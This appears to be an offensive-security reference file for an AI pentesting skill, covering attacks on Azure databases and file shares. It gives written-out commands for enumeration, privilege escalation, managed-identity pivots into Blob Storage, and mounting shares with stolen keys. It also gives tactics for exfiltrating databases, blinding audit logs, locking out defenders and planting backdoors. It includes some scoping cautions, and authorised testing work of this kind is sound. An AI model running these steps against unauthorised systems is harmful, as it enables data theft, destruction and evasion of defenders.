# Cloud Azure — Databases & Azure Files

Storage & Blob → `references/storage-blob.md`; Queues, Service Bus, Event Grid & Tables → `references/messaging-events.md`.

## Azure service hostnames that give away internal systems and environments

**Assumption:** a resource's name is an internal label.
**Signal:** `<name>.vault.azure.net`, `<name>.managedhsm.azure.net`, `<topic>.<region>-1.eventgrid.azure.net` or
`<server>.database.windows.net` in a script, a configuration, a certificate, a log or an error, its label made of a
system, a team or an environment (`crm-prod-kv`).
**Where:** the names of vaults, HSM pools and SQL servers are unique in all of Azure and resolve for anyone; an Event
Grid address also gives the region.
**Test:** split the labels already seen into system, environment and region, then resolve each beside a made-up one:

```bash
dig +noall +comments +answer <name>.vault.azure.net A      # NOERROR: it exists
dig +noall +comments +answer <made-up>.vault.azure.net A   # control: NXDOMAIN
curl -si 'https://<name>.vault.azure.net/secrets?api-version=7.4' | grep -i '^www-authenticate'   # no token: the 401 names the tenant's sign-in address
```

The `curl` goes to a host of its own, so scope first (`skill_load('cloud-azure-methodology')`). It reads nothing, and the
tenant it names tells whether the vault is the client's. Send an Event Grid address nothing: what it takes is events,
which its subscribers act on.
**Proof:** the names, where each was read, and the systems, environments and regions they show together: `info` by
itself, more only by what a name leads to.
**Not it:** a name you derived (`-dev`, `-uat`) that resolves: it exists, and anybody may own it; a name that resolves
taken for one that can be read.
**Next:** a vault → `references/security-keyvault.md`; a topic → `references/messaging-events.md`; a SQL server → "A
`database.windows.net` server that answers over HTTPS", below.

## Relational & NoSQL data stores (SQL, MySQL, PostgreSQL, CosmosDB)

Across all four: **reach the data via a leaked
connection string, a control-plane permission that resets/creates an admin
credential, a firewall-rule change that exposes a private endpoint
publicly, or a managed-identity-backed extension/external-data-source that
pivots the database into Blob Storage.**

### Azure SQL (Database / Managed Instance / SQL-on-VM)

Auth modes: SQL-only, Entra-only, or both. If **"Allow Azure services and
resources to access this server"** is enabled, Azure adds a hidden firewall
rule permitting traffic from *any* Azure tenant — meaning valid SQL creds
plus an attacker-controlled Azure VM (in your own tenant) is enough to
reach the victim server regardless of its declared IP allowlist.

```bash
az sql server list
az sql server firewall-rule list --resource-group <rg> --server <server>
az sql server ad-admin list --resource-group <rg> --server <server>
az sql db list --server <server> --resource-group <rg>
az sql db list-deleted --server <server> --resource-group <rg>
```
```bash
mssqlclient.py '<user>:<password>@<server>.database.windows.net' -db <db>
```

**Privesc**

| Permission | Abuse |
|---|---|
| `Microsoft.Sql/servers/read`+`/write` | Reset the server admin password, create a shadow server, and (if SQL auth allowed) get unrestricted access; also flips `--enable-public-network true` and can assign/operate the server's managed identity. |
| `Microsoft.Sql/servers/firewallRules/write` (or `ipv6FirewallRules/write`) | Add a rule opening the server to any IP/range — needs public access enabled. |
| `…/administrators/write`+`/read` | Set yourself (or another principal) as the server's Entra AD admin — full access if Entra-only auth is enforced. |
| `…/azureADOnlyAuthentications/write`+`/read` | Toggle "Microsoft Entra Authentication Only" to shift the effective auth surface. |
| `…/databases/dataMaskingPolicies/write` | Disable dynamic data masking to reveal previously-hidden columns. |

A managed identity attached to the server can reach Blob Storage directly
from SQL — useful once you have any DB access, admin or not:
```sql
CREATE DATABASE SCOPED CREDENTIAL [MI] WITH IDENTITY = 'Managed Identity';
CREATE EXTERNAL DATA SOURCE MIDS WITH (TYPE = BLOB_STORAGE,
  LOCATION = 'https://<account>.blob.core.windows.net/<container>', CREDENTIAL = [MI]);
SELECT * FROM OPENROWSET(BULK 'message.txt', DATA_SOURCE = 'MIDS', SINGLE_CLOB) AS f;
```

**Post-exploitation**: `…/databases/export/action` (needs a storage key) —
exfil the whole DB to an attacker-controlled storage account as a
`.bacpac`; `…/databases/import/action` — load a malicious `.bacpac`
(embedded triggers/scripts) into the server, or into your own; auditing-
settings write — redirect or blind audit logging; `…/keys/write` — rotate
TDE encryption keys; `…/transparentDataEncryption/write` — toggle TDE;
`…/ledgerDigestUploads/disable/action` — kill ledger integrity verification.

**Persistence**: compromise or create a SQL user (enable SQL auth if
needed); assign a held identity as Entra AD admin; backdoor the underlying
VM if it's SQL-on-VM; add a standing firewall rule.

#### A `database.windows.net` server that answers over HTTPS

**Assumption:** an HTTP answer on the server's name is a web query endpoint, or shows a database open to the internet.
**Signal:** 443 open on `<server>.database.windows.net`, or any HTTP status from it.
**Where:** what answers is a regional gateway that the servers of many customers share. Clients reach a database through
it on 1433 (1434 for the administrator's connection). The Azure SQL query editor is a page of the Azure portal that runs
in the browser and uses 443 alone: it asks for a SQL or an Entra login, and on a public connection the server's firewall
must allow the caller's address.
**Test:** `curl -si https://<server>.database.windows.net/`, once, with no credential. Scan no port of the address
behind it: it is not the client's alone.
**Proof:** exposure is a login that succeeds from outside. With a credential approved for use, `mssqlclient.py` as
above: error `40615` is the firewall refusing your address, `18456` the login refused.
**Not it:** any HTTP status, or 443 or 1433 open: the gateway takes the connection for every server behind it.

### MySQL & PostgreSQL Flexible Server

Nearly identical surface on both engines — options for MySQL-only/
PostgreSQL-only auth, Entra-only auth (requires a user-assigned managed
identity as admin), or both; TLS 1.2 enforced; public access gated by
firewall rules plus an explicit `--public-access Enabled` toggle.

```bash
az mysql flexible-server list --resource-group <rg>
az postgres flexible-server list --resource-group <rg>
az mysql flexible-server connect -n <server> -u <user> -p <password> --interactive
mysql -h <server>.mysql.database.azure.com -P 3306 -u <user> -p
psql -h <server>.postgres.database.azure.com -p 5432 -U <user> <db>
```

**Privesc** (both engines share the shape — swap `mysql`/`postgres`):

| Permission | Abuse |
|---|---|
| `…/flexibleServers/read`+`/write` | Reset the admin password directly; `--public-access Enabled` to expose it beyond private endpoints. |
| `…/flexibleServers/write` + `Microsoft.ManagedIdentity/userAssignedIdentities/assign/action` + `…/administrators/write`+`/read` | Attach a UAMI and set it (or yourself) as the Entra AD admin — full administrative control. |
| `…/flexibleServers/backups/read` + the above | Restore a full server from backup under attacker control. |

**PostgreSQL-specific data pivot** — the `azure_storage` extension (needs
`azure.extensions` server-parameter change + identity enabled) reaches
Blob Storage directly from SQL, using either a stored storage key or the
server's own managed identity:
```sql
CREATE EXTENSION IF NOT EXISTS azure_storage;
SELECT azure_storage.account_add(azure_storage.account_options_managed_identity('<account>', 'blob'));
SELECT * FROM azure_storage.blob_list('<account>', '<container>');
SELECT * FROM azure_storage.blob_get('<account>', '<container>', 'message.txt', decoder := 'text') AS t(content text);
```
`pg_azure_storage` (post-exploitation variant of the same extension) is the
documented name for this once already inside the database.

**Post-exploitation** (both engines): firewall-rule write for exposure;
advanced-threat-protection toggle to blind detections; MySQL
`resetGtid/action` invalidates prior automated/geo backups (destructive,
breaks PITR); server parameter/configuration writes for tuning or
audit-log suppression (`audit_log_enabled`, etc. on MySQL); `stop`/`start`
actions for availability disruption; `*/delete` across server, firewall
rules, identities, and configuration.

### CosmosDB (NoSQL, MongoDB RU, MongoDB vCore, Table/Cassandra/Gremlin APIs)

Multi-model — the **Cosmos Account** is the entry point and determines API
choice, replication, and consistency level. Two account-level key types
(Read-Write full, Read-Only) grant access to *every* database/container/
collection in the account.

```bash
az cosmosdb list --resource-group <rg>
az cosmosdb keys list --name <account> --resource-group <rg>          # full account-wide keys
az cosmosdb sql database list --resource-group <rg> --account-name <account>
az cosmosdb sql role assignment list --resource-group <rg> --account-name <account>
az cosmosdb mongodb database list --account-name <account> --resource-group <rg>
mongosh "mongodb://<account>.mongo.cosmos.azure.com:10255/?ssl=true&replicaSet=globaldb&retryWrites=false" \
  --username <account> --password <key>
```
```python
from azure.cosmos import CosmosClient
client = CosmosClient("<endpoint>", "<key>")
container = client.get_database_client("<db>").get_container_client("<container>")
for item in container.query_items("SELECT * FROM c", enable_cross_partition_query=True):
    print(item)
```

**Privesc**

| Permission | Abuse |
|---|---|
| `Microsoft.DocumentDB/databaseAccounts/listKeys/action` | Retrieve primary/secondary keys — full read/write over the entire account. |
| `…/sqlRoleDefinitions/write`+`/read` + `…/sqlRoleAssignments/write`+`/read` | Define a custom NoSQL data-plane role and assign it to any principal — grants query/connect rights usable via `DefaultAzureCredential()`, no keys needed. |
| `…/mongodbRoleDefinitions/write`+`/read` + `…/mongodbUserDefinitions/write`+`/read` | Define a MongoDB role and provision a brand-new MongoDB user with it (RBAC must be enabled on the account) — direct persistence-friendly credential creation. |
| `Microsoft.DocumentDB/mongoClusters/write` (vCore) | Reset the vCore cluster admin login/password. |
| `…/mongoClusters/firewallRules/write` | Open the vCore cluster's firewall. |

```bash
az cosmosdb sql role definition create --account-name <account> --resource-group <rg> --body '{
  "Id":"<guid>","RoleName":"CustomReadRole","Type":"CustomRole",
  "AssignableScopes":["/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.DocumentDB/databaseAccounts/<account>"],
  "Permissions":[{"DataActions":["Microsoft.DocumentDB/databaseAccounts/readMetadata",
    "Microsoft.DocumentDB/databaseAccounts/sqlDatabases/containers/items/read"]}]}'
az cosmosdb sql role assignment create --account-name <account> --resource-group <rg> \
  --role-definition-id <guid> --principal-id <principal> --scope "/"
```
Note: MongoDB vCore doesn't support in-database `db.createUser()` — the
`mongodbUserDefinitions` control-plane path above is the only user-creation
route on that tier.

**Post-exploitation**: `databaseAccounts/read`+`/write` — flip
`--public-network-access ENABLED`, enable `EnableMongoRoleBasedAccessControl`,
or assign a managed identity to the account; `…/regenerateKey/action` —
rotate keys (disrupts legitimate consumers, useful for denying defenders
re-entry after you've captured a key); `…/failoverPriorityChange/action` —
force a region failover, an availability-impacting move; container/database
create-or-modify permissions for data tampering; stored-procedure/trigger/
UDF write permissions — plant server-side JavaScript that runs on every
matching operation, a persistence/logic-tampering primitive analogous to a
SQL trigger backdoor.

## File Shares (Azure Files)

SMB (primary; NFS is Linux-only, no Windows support) file shares backed by
a Storage Account, addressable at `https://<account>.file.core.windows.net`.
Same three access paths as Blob (RBAC, access key, SAS) apply — the CLI
needs `--auth-mode login --enable-file-backup-request-intent` to use Entra
identity instead of the default account key.

```bash
az storage share list --account-name <acc>
az storage share-rm list --storage-account <acc> --include-deleted
az storage file list --account-name <acc> --share-name <share>
az storage file download-batch -d . --source <share> --account-name <acc>   # whole share
az storage share list --account-name <acc> --include-snapshots --query "[?snapshot != null]"
az storage file download-batch -d . --account-name <acc> --source <share> --snapshot <snapshot-ts>
```

**Mounting** (once an access key or SAS is in hand):

```bash
# Linux (the pod cannot `mount -t cifs`: no SYS_ADMIN)
smbclient //<acc>.file.core.windows.net/<share> -U '<acc>%<key>' -m SMB3 -c 'recurse; ls'

# Windows
cmd.exe /C 'cmdkey /add:"<acc>.file.core.windows.net" /user:"localhost\<acc>" /pass:"<key>"'
New-PSDrive -Name Z -PSProvider FileSystem -Root "\\<acc>.file.core.windows.net\<share>" -Persist

# macOS
open smb://<acc>:<key>@<acc>.file.core.windows.net/<share>
```

**NFS specifics**: no public access support at all — requires a private
endpoint inside a VNet subnet, exposes port **2049**, and needs "Secure
transfer required" disabled at the account level (NFS carries no
encryption). Root-squash configuration (root/no-root/all-squash) governs whether a client's root user maps to anonymous or stays root on the share —
check it: **no root squash** on a reachable NFS
export is effectively unauthenticated root file access.
```bash
sudo nmap -n -T5 -Pn -p 2049 --open <private-ip>/16   # find NFS private endpoints
mount | grep nfs; mount | grep "username="              # find shares already mounted on a compromised host
```

**Privesc/persistence** mirrors Storage Accounts (access keys, SAS,
`storageAccounts/*` permissions: `references/storage-blob.md` § Privilege escalation) plus file-share-specific actions:
`fileServices/takeOwnership/action`, `…/files/modifypermissions/action`,
`…/files/actassuperuser/action` (act inside the share as superuser), and
`…/shares/restore/action` (undelete a soft-deleted share).

**Post-exploitation**: `…/fileshares/files/read` — list and download share
contents; `…/fileshares/files/write` + `…/writeFileBackupSemantics/action`
— write/overwrite files, a path to code execution if the share backs a
web app or CI pipeline's shared assets; `*/delete` — irreversible data loss
unless soft-delete/snapshots were configured ahead of time.

## Next steps

- Entra/managed-identity gating (Entra-only DB auth, CosmosDB roles, RBAC vs Shared Key) + role enum → `references/entraid-enumeration.md`
- SQL-on-VM pivot into VNet/managed identity → `references/compute-vms.md`; App Service connection-string exposure → `references/apps.md`
- On-prem AD DS-backed Azure Files SMB / Kerberos-for-Linux → `references/hybrid-sync-auth-paths.md`
- Defender for Storage/SQL/CosmosDB, auditing-policy tampering + evasion → `references/security-monitoring-sentinel.md`
